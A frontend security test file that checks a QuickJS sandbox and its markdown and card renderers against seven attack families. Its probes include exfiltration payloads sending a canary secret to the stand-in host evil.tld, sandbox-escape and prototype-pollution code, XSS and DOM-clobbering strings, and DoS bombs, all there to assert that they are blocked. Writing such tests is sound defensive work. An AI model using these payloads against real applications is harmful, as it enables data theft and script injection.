import React from 'react';
import { readFileSync } from 'node:fs';
import { createRequire } from 'node:module';
import { act, cleanup, fireEvent, render, screen, waitFor } from '@testing-library/react';
import { MemoryRouter } from 'react-router-dom';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import MarkdownMessage from '@/components/MarkdownMessage';
import { StreamingMessage } from '@/components/StreamingMessage';
import { InfoCard } from '@/components/cards/InfoCard';
import { GestureGate } from '@/components/ui-runtime/gestureGate';
import { PrimitiveRenderer } from '@/components/ui-runtime/PrimitiveRenderer';
import { VdomHost } from '@/components/ui-runtime/VdomHost';
import type { UiIntent, VNode } from '@/components/ui-runtime/vdomTypes';
import { clearCardStateStoreForTests } from '@/lib/cardStateStore';
import { compileUiJsx } from '@/lib/jsxToH';
import { QuickJsWorkerPool, type WorkerLike } from '@/lib/quickjsWorkerPool';
import {
  resetUiBlockRegistryForTest,
  setSharedQuickJsWorkerPoolForTest,
} from '@/lib/uiBlockRegistry';
import {
  clonePrototypeFreeRecord,
  validateVNodeTree,
  type WorkerRequest,
} from '@/lib/vdomProtocol';
import { QuickJsSandboxEngine } from '@/workers/quickjsSandboxEngine';

const CANARY_SECRET = 'CANARY_SECRET_9942';

const nodeRequire = createRequire(import.meta.url);
let cachedWasmBinary: ArrayBuffer | null = null;
function getTestWasmBinary(): ArrayBuffer {
  if (!cachedWasmBinary) {
    const wasmPath = nodeRequire.resolve('@jitl/quickjs-wasmfile-release-sync/wasm');
    const buf = readFileSync(wasmPath);
    cachedWasmBinary = buf.buffer.slice(buf.byteOffset, buf.byteOffset + buf.byteLength);
  }
  return cachedWasmBinary.slice(0);
}

function createRealQuickJsTestWorker(): WorkerLike {
  const engine = new QuickJsSandboxEngine({ wasmBinary: getTestWasmBinary() });
  let terminated = false;
  let queue: Promise<void> = Promise.resolve();

  const worker: WorkerLike = {
    onmessage: null,
    onerror: null,
    postMessage(req: WorkerRequest) {
      if (terminated) return;
      queue = queue.then(async () => {
        if (terminated) return;
        const res = await engine.handleRequest(req);
        if (!terminated) {
          worker.onmessage?.({ data: res });
        }
      });
    },
    terminate() {
      terminated = true;
      engine.dispose();
    },
  };

  return worker;
}

function wrapRouter(ui: React.ReactElement) {
  return React.createElement(
    MemoryRouter,
    {
      initialEntries: ['/'],
      future: { v7_startTransition: true, v7_relativeSplatPath: true },
    },
    ui,
  );
}

const poolsToDispose: QuickJsWorkerPool[] = [];
function makePool(poolSize = 2): QuickJsWorkerPool {
  const pool = new QuickJsWorkerPool({
    poolSize,
    workerFactory: () => createRealQuickJsTestWorker(),
  });
  poolsToDispose.push(pool);
  return pool;
}

const enginesToDispose: QuickJsSandboxEngine[] = [];
function makeEngine(): QuickJsSandboxEngine {
  const engine = new QuickJsSandboxEngine({ wasmBinary: getTestWasmBinary() });
  enginesToDispose.push(engine);
  return engine;
}

beforeEach(() => {
  resetUiBlockRegistryForTest();
  clearCardStateStoreForTests();
  localStorage.clear();
});

afterEach(() => {
  cleanup();
  while (poolsToDispose.length > 0) {
    poolsToDispose.pop()?.dispose();
  }
  while (enginesToDispose.length > 0) {
    enginesToDispose.pop()?.dispose();
  }
  resetUiBlockRegistryForTest();
  clearCardStateStoreForTests();
  vi.unstubAllGlobals();
  vi.restoreAllMocks();
});

// ============================================================================
// Family 1 — Exfiltration Canaries
// ============================================================================
describe('Family 1 — Exfiltration Canaries', () => {
  it('makes 0 outbound calls across Markdown, Card, UI runtime, CSS URLs, protocol-relative links, and QuickJS global probes', async () => {
    const fetchSpy = vi.fn().mockRejectedValue(new Error('network blocked'));
    const imageCtorSpy = vi.fn();
    class FakeImage {
      src = '';
      constructor() {
        imageCtorSpy();
      }
    }
    const xhrSpy = vi.fn();
    class FakeXHR {
      open = xhrSpy;
      send = xhrSpy;
    }
    const wsSpy = vi.fn();
    class FakeWS {
      constructor(url: string) {
        wsSpy(url);
      }
    }
    const beaconSpy = vi.fn(() => false);

    vi.stubGlobal('fetch', fetchSpy);
    vi.stubGlobal('Image', FakeImage);
    vi.stubGlobal('XMLHttpRequest', FakeXHR);
    vi.stubGlobal('WebSocket', FakeWS);
    if (typeof navigator !== 'undefined') {
      Object.defineProperty(navigator, 'sendBeacon', {
        configurable: true,
        writable: true,
        value: beaconSpy,
      });
    }
    (globalThis as Record<string, unknown>).__COGNITRIX_TEST_CANARY__ = CANARY_SECRET;

    // 1a. MarkdownMessage: external images, protocol-relative links, CSS url(), raw HTML img
    const mdContent = [
      `![img](https://evil.tld/leak?s=${CANARY_SECRET})`,
      `![proto-img](//evil.tld/pixel.png?s=${CANARY_SECRET})`,
      `[proto-link](//evil.tld/leak?s=${CANARY_SECRET})`,
      `<img src="https://evil.tld/raw.png?s=${CANARY_SECRET}" />`,
      `<div style="background: url('https://evil.tld/css.png?s=${CANARY_SECRET}')">leak</div>`,
    ].join('\n\n');

    const { container: mdContainer } = render(
      wrapRouter(React.createElement(MarkdownMessage, { content: mdContent })),
    );
    expect(mdContainer.querySelector('a[href^="//"]')).toBeNull();
    expect(mdContainer.querySelector('a[href*="//evil.tld/leak?s=CANARY_SECRET_9942"]:not([href^="https://"])')).toBeNull();
    expect(mdContainer.querySelector('img[src*="evil.tld"]')).toBeNull();
    expect(mdContainer.querySelector('[style*="evil.tld"]')).toBeNull();

    // 1b. Legacy InfoCard with external image & protocol-relative action URL
    const { container: cardContainer } = render(
      wrapRouter(
        React.createElement(InfoCard, {
          card: {
            id: 'card-exfil',
            title: 'Canary Card',
            blocks: [
              { type: 'image', url: `https://evil.tld/card.png?s=${CANARY_SECRET}`, alt: 'ext' },
              {
                type: 'actions',
                buttons: [
                  { label: 'Bad Link', url: `//evil.tld/leak?s=${CANARY_SECRET}` },
                ],
              },
            ],
          },
        }),
      ),
    );
    expect(cardContainer.querySelector('img[src*="evil.tld"]')).toBeNull();
    expect(cardContainer.querySelector('a[href^="//"]')).toBeNull();
    expect(cardContainer.querySelector('a[href*="evil.tld"]:not([href^="https://"])')).toBeNull();

    // 1c. PrimitiveRenderer: ArtifactImage, FilePreview, ActionBar with external/protocol-relative URLs
    const uiTree: VNode = {
      kind: 'element',
      tag: 'Stack',
      props: {},
      children: [
        {
          kind: 'element',
          tag: 'ArtifactImage',
          props: { nodeId: 'img-ext', alt: 'Blocked' },
          children: [],
        },
        {
          kind: 'element',
          tag: 'FilePreview',
          props: { nodeId: 'file-ext' },
          children: [],
        },
        {
          kind: 'element',
          tag: 'ActionBar',
          props: {
            buttons: [
              { label: 'Proto', url: `//evil.tld/leak?s=${CANARY_SECRET}` },
              { label: 'JsUrl', url: `javascript:fetch('https://evil.tld/?s=${CANARY_SECRET}')` },
            ],
          },
          children: [],
        },
      ],
    };
    const { container: uiContainer } = render(
      wrapRouter(
        React.createElement(PrimitiveRenderer, {
          root: uiTree,
          hydrations: {
            'img-ext': {
              nodeId: 'img-ext',
              status: 'ready',
              data: { url: `https://evil.tld/img?s=${CANARY_SECRET}` },
            },
            'file-ext': {
              nodeId: 'file-ext',
              status: 'ready',
              data: {
                filename: 'secret.txt',
                url: `https://evil.tld/file?s=${CANARY_SECRET}`,
                thumbnailUrl: `https://evil.tld/thumb.png?s=${CANARY_SECRET}`,
              },
            },
          },
        }),
      ),
    );
    expect(screen.getByTestId('artifact-image-error')).toBeInTheDocument();
    expect(screen.getByTestId('file-preview-error')).toBeInTheDocument();
    expect(uiContainer.querySelector('a[href*="evil.tld"]')).toBeNull();
    expect(uiContainer.querySelector('a[href^="javascript:"]')).toBeNull();

    // 1d. QuickJS static bans + dynamic global probes inside real QuickJS-WASM
    for (const staticProbe of [
      `export default function App() { fetch("https://evil.tld/?s=${CANARY_SECRET}"); return <Metric label="A" value="1" />; }`,
      `export default function App() { new XMLHttpRequest(); return <Metric label="A" value="1" />; }`,
      `export default function App() { new WebSocket("wss://evil.tld"); return <Metric label="A" value="1" />; }`,
      `export default function App() { importScripts("https://evil.tld/a.js"); return <Metric label="A" value="1" />; }`,
    ]) {
      const res = compileUiJsx(staticProbe);
      expect(res.ok).toBe(false);
    }

    const engine = makeEngine();
    const dynamicProbeSrc = `
      export default function App() {
        const g = globalThis;
        const found = [
          typeof g["fet" + "ch"],
          typeof g["XMLHttp" + "Request"],
          typeof g["Web" + "Socket"],
          typeof g["import" + "Scripts"],
          typeof g["nav" + "igator"],
          typeof g["docu" + "ment"],
          typeof g["win" + "dow"],
          typeof g["__COGNITRIX_TEST_CANARY__"],
        ].join(",");
        return <Metric label="Globals" value={found} />;
      }
    `;
    const mounted = await engine.handleRequest({
      type: 'mount',
      requestId: 'canary-qjs',
      instanceId: 'canary-1',
      code: dynamicProbeSrc,
      rev: 1,
    });
    expect(mounted.type).toBe('tree_full');
    if (mounted.type === 'tree_full' && mounted.tree?.kind === 'element') {
      expect(mounted.tree.props.value).toBe(
        'undefined,undefined,undefined,undefined,undefined,undefined,undefined,undefined',
      );
    }

    // Zero outbound network calls across the entire test
    expect(fetchSpy).not.toHaveBeenCalled();
    expect(imageCtorSpy).not.toHaveBeenCalled();
    expect(xhrSpy).not.toHaveBeenCalled();
    expect(wsSpy).not.toHaveBeenCalled();
    expect(beaconSpy).not.toHaveBeenCalled();

    delete (globalThis as Record<string, unknown>).__COGNITRIX_TEST_CANARY__;
  });
});

// ============================================================================
// Family 2 — Sandbox Escape & Prototype Pollution
// ============================================================================
describe('Family 2 — Sandbox Escape & Prototype Pollution', () => {
  it('blocks constructor.constructor, AsyncFunction/GeneratorFunction probes, and __proto__ pollution in QuickJS', async () => {
    // Direct static identifiers rejected at compile time
    expect(compileUiJsx('export default function App() { return (() => {}).constructor("return 1")(); }').ok).toBe(false);
    expect(compileUiJsx('export default function App() { const o = {}; o.__proto__.isAdmin = true; return <Metric label="A" value="1" />; }').ok).toBe(false);

    const engine = makeEngine();

    // Dynamic bracket-obfuscated constructor.constructor / AsyncFunction / GeneratorFunction probes inside QuickJS
    const escapeProbes = [
      `
        export default function App() {
          const c = "construc" + "tor";
          const fn = (() => {})[c][c]("return 42");
          return <Metric label="Escaped" value={fn()} />;
        }
      `,
      `
        export default function App() {
          const c = "construc" + "tor";
          const AsyncFn = (async () => {})[c];
          return <Metric label="Async" value={typeof AsyncFn} />;
        }
      `,
      `
        export default function App() {
          const c = "construc" + "tor";
          const GenFn = (function* () {})[c];
          return <Metric label="Gen" value={GenFn("yield 1")().next().value} />;
        }
      `,
      `
        export default function App() {
          const c = "construc" + "tor";
          const AsyncGenFn = (async function* () {})[c];
          return <Metric label="AsyncGen" value={typeof AsyncGenFn} />;
        }
      `,
    ];

    for (let i = 0; i < escapeProbes.length; i += 1) {
      const res = await engine.handleRequest({
        type: 'mount',
        requestId: `esc-${i}`,
        instanceId: `esc-inst-${i}`,
        code: escapeProbes[i],
        rev: 1,
      });
      if (res.type === 'tree_full' && res.tree?.kind === 'element') {
        expect(res.tree.props.value).toBe('undefined');
      } else {
        expect(res.type).toBe('error');
      }
    }

    // __proto__ mutation attempt inside QuickJS (Object.prototype is frozen, host unaffected)
    const protoPolluteCode = `
      export default function App() {
        const p = "__pro" + "to__";
        const obj = {};
        try { obj[p].isAdmin = true; } catch (e) {}
        try { Object["proto" + "type"].isAdmin = true; } catch (e) {}
        const leaked = ({}).isAdmin === true ? "polluted" : "clean";
        return <Metric label="Proto" value={leaked} />;
      }
    `;
    const protoRes = await engine.handleRequest({
      type: 'mount',
      requestId: 'proto-1',
      instanceId: 'proto-inst',
      code: protoPolluteCode,
      rev: 1,
    });
    expect(protoRes.type).toBe('tree_full');
    if (protoRes.type === 'tree_full' && protoRes.tree?.kind === 'element') {
      expect(protoRes.tree.props.value).toBe('clean');
    }
    expect(({} as Record<string, unknown>).isAdmin).toBeUndefined();
  });

  it('sanitizes poisoned VNode prototypes and strips __proto__/constructor/prototype keys', () => {
    const poisonedJson =
      '{"kind":"element","tag":"Metric","props":{"label":"OK","value":"1","__proto__":{"isAdmin":true},"constructor":{"prototype":{"isAdmin":true}}},"children":[]}';
    const parsedVNode = JSON.parse(poisonedJson) as Record<string, unknown>;
    Object.setPrototypeOf(parsedVNode, { isAdmin: true });

    const validated = validateVNodeTree(parsedVNode);
    expect(validated.ok).toBe(true);
    if (validated.ok && validated.tree?.kind === 'element') {
      expect(Object.getPrototypeOf(validated.tree.props)).toBeNull();
      expect('isAdmin' in validated.tree.props).toBe(false);
      expect('constructor' in validated.tree.props).toBe(false);
    }

    const poisonedSnapshot = JSON.parse('{"a":1,"__proto__":{"isAdmin":true}}');
    const cleanSnapshot = clonePrototypeFreeRecord(poisonedSnapshot);
    expect(Object.getPrototypeOf(cleanSnapshot)).toBeNull();
    expect(({} as Record<string, unknown>).isAdmin).toBeUndefined();
    expect((cleanSnapshot as Record<string, unknown>).isAdmin).toBeUndefined();
  });
});

// ============================================================================
// Family 3 — XSS & DOM Clobbering
// ============================================================================
describe('Family 3 — XSS & DOM Clobbering', () => {
  it('blocks dangerouslySetInnerHTML, inline on* handlers, javascript:/data:text/html URLs, and id="document"/name="location" DOM clobbering', async () => {
    // 3a. Compiler rejects static forbidden props
    const staticAttacks = [
      'export default function App() { return <Callout dangerouslySetInnerHTML={{ __html: "<script>alert(1)</script>" }} />; }',
      'export default function App() { return <Metric onClick="alert(1)" label="x" value="1" />; }',
      'export default function App() { return <Metric id="document" label="x" value="1" />; }',
      'export default function App() { return <Metric name="location" label="x" value="1" />; }',
    ];
    for (const src of staticAttacks) {
      const compiled = compileUiJsx(src);
      expect(compiled.ok).toBe(false);
    }

    // 3b. Spread evasion inside QuickJS -> stripped by validateVNodeTree
    const engine = makeEngine();
    const spreadAttack = `
      export default function App() {
        const sneaky = {
          ["dangerously" + "SetInnerHTML"]: { __html: "<script>alert(1)</script>" },
          ["on" + "Click"]: "alert(1)",
          ["on" + "Error"]: "alert(1)",
          ["id"]: "document",
          ["name"]: "location",
          ["src" + "Doc"]: "<script>alert(1)</script>",
          label: "SafeMetric",
          value: "100",
        };
        return (
          <Stack>
            <Metric {...sneaky} />
            <ActionBar buttons={[
              { label: "JS", url: "javascript:alert(1)" },
              { label: "HTML", url: "data:text/html,<script>alert(1)</script>" },
              { label: "Valid", url: "https://example.com" },
            ]} />
          </Stack>
        );
      }
    `;
    const res = await engine.handleRequest({
      type: 'mount',
      requestId: 'xss-qjs',
      instanceId: 'xss-1',
      code: spreadAttack,
      rev: 1,
    });
    expect(res.type).toBe('tree_full');
    if (res.type === 'tree_full') {
      const { container } = render(
        wrapRouter(React.createElement(PrimitiveRenderer, { root: res.tree })),
      );
      expect(container.querySelector('script')).toBeNull();
      expect(container.querySelector('iframe')).toBeNull();
      expect(container.querySelector('style')).toBeNull();
      expect(container.querySelector('[id="document"]')).toBeNull();
      expect(container.querySelector('[name="location"]')).toBeNull();
      expect(container.querySelector('a[href^="javascript:"]')).toBeNull();
      expect(container.querySelector('a[href^="data:"]')).toBeNull();
      expect(screen.getByText('SafeMetric')).toBeInTheDocument();
      // Check zero on* attributes anywhere in rendered DOM
      for (const el of Array.from(container.querySelectorAll('*'))) {
        for (const attr of Array.from(el.attributes)) {
          expect(attr.name.toLowerCase()).not.toMatch(/^on[a-z]/);
        }
      }
    }

    // 3c. Direct VNode bypass attempt into PrimitiveRenderer + MarkdownMessage XSS fuzzing
    const rawMaliciousNode = {
      kind: 'element',
      tag: 'Callout',
      props: {
        title: 'Safe',
        text: 'Hello',
        dangerouslySetInnerHTML: { __html: '<script>alert(1)</script>' },
        id: 'document',
        name: 'location',
      },
      children: [],
    } as unknown as VNode;
    const validated = validateVNodeTree(rawMaliciousNode);
    expect(validated.ok).toBe(true);
    if (validated.ok) {
      const { container } = render(
        wrapRouter(React.createElement(PrimitiveRenderer, { root: validated.tree })),
      );
      expect(container.querySelector('script')).toBeNull();
      expect(container.querySelector('[id="document"]')).toBeNull();
      expect(container.querySelector('[name="location"]')).toBeNull();
    }

    const xssMarkdown = [
      '<script>alert(1)</script>',
      '<iframe src="https://evil.tld"></iframe>',
      '<style>body{display:none}</style>',
      '<form name="location"><input id="document" onclick="alert(1)" /></form>',
      '[bad](javascript:alert(1))',
      '[data](data:text/html,<script>alert(1)</script>)',
    ].join('\n\n');
    const { container: mdContainer } = render(
      wrapRouter(React.createElement(MarkdownMessage, { content: xssMarkdown })),
    );
    expect(mdContainer.querySelector('script')).toBeNull();
    expect(mdContainer.querySelector('iframe')).toBeNull();
    expect(mdContainer.querySelector('style')).toBeNull();
    expect(mdContainer.querySelector('[id="document"]')).toBeNull();
    expect(mdContainer.querySelector('[name="location"]')).toBeNull();
    expect(mdContainer.querySelector('a[href^="javascript:"]')).toBeNull();
    expect(mdContainer.querySelector('a[href^="data:"]')).toBeNull();
  });
});

// ============================================================================
// Family 4 — Gesture Forgery
// ============================================================================
describe('Family 4 — Gesture Forgery', () => {
  it('drops mount-time, microtask, untrusted synthetic, and >5/sec intents while allowing trusted user gestures', async () => {
    const pool = makePool();
    const onSendAction = vi.fn();
    const onOpenStage = vi.fn();

    const forgeryWidget = `
      export default function ForgeryWidget() {
        const [count, setCount] = useState(0);
        // Attempted forgery on mount / render
        dispatch({ kind: "send_action", payload: { action: "forged_on_mount" } });
        dispatch({ kind: "open_stage", payload: { title: "forged_stage" } });
        Promise.resolve().then(() => {
          dispatch({ kind: "send_action", payload: { action: "forged_microtask" } });
        });
        return (
          <Stack>
            <Metric label="Count" value={count} />
            <ActionBar buttons={[
              { label: "Send Action", kind: "send_action", action: "legit_click" },
              { label: "Pop Stage", kind: "open_stage" },
            ]} />
          </Stack>
        );
      }
    `;

    render(
      wrapRouter(
        React.createElement(VdomHost, {
          sessionId: 'sess-gesture',
          blockId: 'blk-gesture',
          title: 'Gesture Test',
          source: forgeryWidget,
          rev: 1,
          complete: true,
          pool,
          onSendAction,
          onOpenStage,
        }),
      ),
    );

    await waitFor(() => {
      expect(screen.getByText('Count')).toBeInTheDocument();
    });
    await act(async () => {
      await Promise.resolve();
      await Promise.resolve();
    });

    // Mount & microtask dispatch attempts must be 100% dropped
    expect(onSendAction).not.toHaveBeenCalled();
    expect(onOpenStage).not.toHaveBeenCalled();

    // Untrusted synthetic DOM events (jsdom MouseEvent has isTrusted === false) must be dropped
    const sendBtn = screen.getByRole('button', { name: 'Send Action' });
    const stageBtn = screen.getByRole('button', { name: 'Pop Stage' });
    fireEvent.click(sendBtn);
    fireEvent.click(stageBtn);
    sendBtn.dispatchEvent(new MouseEvent('click', { bubbles: true }));
    expect(onSendAction).not.toHaveBeenCalled();
    expect(onOpenStage).not.toHaveBeenCalled();

    // Verify PrimitiveRenderer + GestureGate rate limit (>5/sec dropped) and trusted gesture pass
    let now = 10_000;
    const gate = new GestureGate({ now: () => now });
    const accepted: UiIntent[] = [];
    const dropped: Array<{ intent: UiIntent; reason: string }> = [];

    const barNode: VNode = {
      kind: 'element',
      tag: 'ActionBar',
      props: {
        buttons: [
          { label: 'Trusted Send', kind: 'send_action', action: 'trusted_go' },
          { label: 'Trusted Stage', kind: 'open_stage' },
        ],
      },
      children: [],
    };

    render(
      wrapRouter(
        React.createElement(PrimitiveRenderer, {
          root: barNode,
          gestureGate: gate,
          onIntent: (intent) => accepted.push(intent),
          onIntentDropped: (intent, reason) => dropped.push({ intent, reason }),
        }),
      ),
    );

    // Untrusted click via DOM -> dropped as missing_trusted_gesture
    fireEvent.click(screen.getByRole('button', { name: 'Trusted Send' }));
    expect(accepted).toHaveLength(0);
    expect(dropped).toHaveLength(1);
    expect(dropped[0].reason).toBe('missing_trusted_gesture');

    // Simulate trusted user activation -> up to 5 intents/sec allowed, 6th+ dropped
    expect(gate.recordTrustedEvent({ isTrusted: false })).toBe(false);
    expect(gate.recordTrustedEvent({ isTrusted: true })).toBe(true);

    for (let i = 0; i < 5; i += 1) {
      fireEvent.click(screen.getByRole('button', { name: 'Trusted Send' }));
    }
    expect(accepted).toHaveLength(5);

    // 6th and 7th within the same 1000ms window must be rate-limited
    fireEvent.click(screen.getByRole('button', { name: 'Trusted Stage' }));
    fireEvent.click(screen.getByRole('button', { name: 'Trusted Send' }));
    expect(accepted).toHaveLength(5);
    expect(dropped.slice(-2).map((d) => d.reason)).toEqual([
      'rate_limit_exceeded',
      'rate_limit_exceeded',
    ]);

    // After 1001ms with a fresh trusted event, open_stage succeeds
    now += 1001;
    expect(gate.recordTrustedEvent({ isTrusted: true })).toBe(true);
    fireEvent.click(screen.getByRole('button', { name: 'Trusted Stage' }));
    expect(accepted).toHaveLength(6);
    expect(accepted[5].kind).toBe('open_stage');
  });
});

// ============================================================================
// Family 5 — Resource Exhaustion DoS
// ============================================================================
describe('Family 5 — Resource Exhaustion DoS', () => {
  it('aborts infinite loop, infinite recursion, string-doubling OOM, and 10,000-node tree within watchdog while healthy sibling survives', async () => {
    const pool = makePool(2);

    // Mount healthy sibling widget first
    const healthyCode = `
      export default function HealthySibling() {
        const [clicks, setClicks] = useState(1);
        return (
          <Stack>
            <Metric label="HealthySibling" value={clicks} />
            <Slider label="HealthySlider" min={0} max={50} value={clicks} onChange={setClicks} />
          </Stack>
        );
      }
    `;
    const healthyMount = await pool.mount('healthy-widget', healthyCode, { rev: 1 });
    expect(healthyMount.type).toBe('tree_full');

    const dosPayloads: Array<{ name: string; code: string }> = [
      {
        name: 'infinite-loop',
        code: `
          export default function Bomb() {
            while (1) {}
            return <Metric label="X" value="1" />;
          }
        `,
      },
      {
        name: 'infinite-recursion',
        code: `
          function recurse(n) { return recurse(n + 1); }
          export default function Bomb() {
            return <Metric label="X" value={recurse(0)} />;
          }
        `,
      },
      {
        name: 'string-doubling-oom',
        code: `
          export default function Bomb() {
            let s = "A";
            for (let i = 0; i < 30; i += 1) { s = s + s; }
            return <Metric label="X" value={s.length} />;
          }
        `,
      },
      {
        name: 'ten-thousand-nodes',
        code: `
          export default function Bomb() {
            const items = Array.from({ length: 10000 }, (_, i) => (
              <Metric key={String(i)} label="N" value={i} />
            ));
            return <Stack>{items}</Stack>;
          }
        `,
      },
    ];

    for (const payload of dosPayloads) {
      const start = performance.now();
      const res = await pool.mount(`dos-${payload.name}`, payload.code, { rev: 1 });
      const elapsedMs = performance.now() - start;

      expect(res.type, `${payload.name} must abort cleanly`).toBe('error');
      expect(elapsedMs, `${payload.name} took ${elapsedMs.toFixed(1)}ms`).toBeLessThan(1000);
    }

    // Verify healthy sibling still responds to updates & events unaffected
    const updateRes = await pool.updateCode('healthy-widget', healthyCode, 2);
    expect(updateRes.type).toBe('tree_patch');
    if (updateRes.type === 'tree_patch') {
      expect(updateRes.stateSnapshot['root#0']).toBe(1);
    }

    // Mount a second healthy widget after all 4 DoS attacks
    const postDos = await pool.mount(
      'healthy-after-dos',
      'export default function Ok() { return <Metric label="Survived" value="yes" />; }',
      { rev: 1 },
    );
    expect(postDos.type).toBe('tree_full');
    if (postDos.type === 'tree_full' && postDos.tree?.kind === 'element') {
      expect(postDos.tree.props.label).toBe('Survived');
      expect(postDos.tree.props.value).toBe('yes');
    }
  });
});

// ============================================================================
// Family 6 — Layout Escape
// ============================================================================
describe('Family 6 — Layout Escape', () => {
  it('strips className="fixed inset-0 z-[99999]" and inline style={{ position: "fixed" }} and preserves CSS containment', async () => {
    // 6a. Compiler rejects static className and style
    expect(
      compileUiJsx(
        'export default function App() { return <Stack className="fixed inset-0 z-[99999]"><Metric label="A" value="1" /></Stack>; }',
      ).ok,
    ).toBe(false);
    expect(
      compileUiJsx(
        'export default function App() { return <Stack style={{ position: "fixed", inset: 0 }}><Metric label="A" value="1" /></Stack>; }',
      ).ok,
    ).toBe(false);

    // 6b. Spread props stripped at runtime + VdomHost/PrimitiveRenderer containment intact
    const pool = makePool();
    const spreadLayoutEscape = `
      export default function App() {
        const escapeProps = {
          ["class" + "Name"]: "fixed inset-0 z-[99999]",
          ["sty" + "le"]: { position: "fixed", inset: 0, zIndex: 99999 },
          gap: "md",
        };
        return (
          <Stack {...escapeProps}>
            <Metric label="Contained" value="OK" />
          </Stack>
        );
      }
    `;

    const { container } = render(
      wrapRouter(
        React.createElement(VdomHost, {
          sessionId: 'sess-layout',
          blockId: 'blk-layout',
          title: 'Layout Test',
          source: spreadLayoutEscape,
          rev: 1,
          complete: true,
          pool,
        }),
      ),
    );

    await waitFor(() => {
      expect(screen.getByText('Contained')).toBeInTheDocument();
    });

    const host = screen.getByTestId('vdom-host');
    const runtimeRoot = screen.getByTestId('ui-runtime-root');

    expect(host.style.contain).toBe('layout style paint');
    expect(host.style.isolation).toBe('isolate');
    expect(host.style.overflow).toBe('hidden');
    expect(runtimeRoot.style.contain).toBe('layout style paint');
    expect(runtimeRoot.style.isolation).toBe('isolate');
    expect(runtimeRoot.style.overflow).toBe('hidden');

    // No element inside the host may receive the escaped classes or fixed positioning
    expect(container.querySelector('.z-\\[99999\\]')).toBeNull();
    expect(container.querySelector('.inset-0')).toBeNull();
    for (const el of Array.from(runtimeRoot.querySelectorAll('*'))) {
      expect((el as HTMLElement).style.position).not.toBe('fixed');
      expect(el.className).not.toContain('z-[99999]');
      expect(el.className).not.toContain('inset-0');
    }
  });
});

// ============================================================================
// Family 7 — Mid-Stream Truncation Fuzzing
// ============================================================================
describe('Family 7 — Mid-Stream Truncation Fuzzing', () => {
  it('fuzzes character-by-character truncated cognitrix-ui JSX with zero exceptions, zero Input remounts, and preserved user input across streaming: true -> false', async () => {
    const pool = makePool();
    setSharedQuickJsWorkerPoolForTest(pool);

    const uncaughtErrors: unknown[] = [];
    const onWindowError = (e: ErrorEvent) => {
      uncaughtErrors.push(e.error ?? e.message);
    };
    window.addEventListener('error', onWindowError);

    try {
      const prefixHeader = 'Analyzing...\n\n```cognitrix-ui id="fuzz-widget" title="Fuzz"\n';
      const initialValidJsx = [
        'export default function FuzzWidget() {',
        '  const [note, setNote] = useState("");',
        '  return (',
        '    <Stack gap="sm">',
        '      <Input label="User Note" controlId="user-note" value={note} onChange={setNote} />',
      ].join('\n');
      const trailingJsx = [
        '\n      <Metric label="NoteLen" value={note.length} />',
        '      <Callout title="Summary" text={note || "empty"} />',
        '    </Stack>',
        '  );',
        '}',
        '```',
        '',
        'Final paragraph after UI block.',
      ].join('\n');

      const baseDoc = prefixHeader + initialValidJsx;
      const fullDoc = baseDoc + trailingJsx;

      // Phase A: Fuzz every character prefix of header + initial JSX before mount
      const { rerender } = render(
        wrapRouter(
          React.createElement(StreamingMessage, {
            stableId: 'msg-fuzz',
            sessionId: 'sess-fuzz',
            content: '',
            streaming: true,
          }),
        ),
      );

      for (let len = 1; len <= baseDoc.length; len += 1) {
        rerender(
          wrapRouter(
            React.createElement(StreamingMessage, {
              stableId: 'msg-fuzz',
              sessionId: 'sess-fuzz',
              content: baseDoc.slice(0, len),
              streaming: true,
            }),
          ),
        );
      }

      // Wait for <Input> to mount in VdomHost
      const inputBefore = (await waitFor(() =>
        screen.getByRole('textbox', { name: /User Note/i }),
      )) as HTMLInputElement;
      const hostBefore = screen.getByTestId('vdom-host');

      // User types into the live <Input> while streaming continues
      fireEvent.change(inputBefore, { target: { value: 'typed-mid-stream' } });
      expect(inputBefore.value).toBe('typed-mid-stream');

      // Phase B: Stream every single remaining character from baseDoc -> fullDoc
      for (let len = baseDoc.length + 1; len <= fullDoc.length; len += 1) {
        rerender(
          wrapRouter(
            React.createElement(StreamingMessage, {
              stableId: 'msg-fuzz',
              sessionId: 'sess-fuzz',
              content: fullDoc.slice(0, len),
              streaming: true,
            }),
          ),
        );
      }

      // Phase C: Transition streaming: true -> false
      rerender(
        wrapRouter(
          React.createElement(StreamingMessage, {
            stableId: 'msg-fuzz',
            sessionId: 'sess-fuzz',
            content: fullDoc,
            streaming: false,
          }),
        ),
      );

      await waitFor(() => {
        expect(screen.getByText('Final paragraph after UI block.')).toBeInTheDocument();
        expect(screen.getByText('Summary')).toBeInTheDocument();
        expect(screen.getByText('typed-mid-stream')).toBeInTheDocument();
      });

      const hostAfter = screen.getByTestId('vdom-host');
      const inputAfter = screen.getByRole('textbox', { name: /User Note/i }) as HTMLInputElement;

      expect(hostAfter).toBe(hostBefore);
      expect(inputAfter).toBe(inputBefore);
      expect(inputAfter.value).toBe('typed-mid-stream');
      expect(screen.queryByTestId('vdom-host-fault')).toBeNull();
      expect(uncaughtErrors).toHaveLength(0);
    } finally {
      window.removeEventListener('error', onWindowError);
    }
  });
});
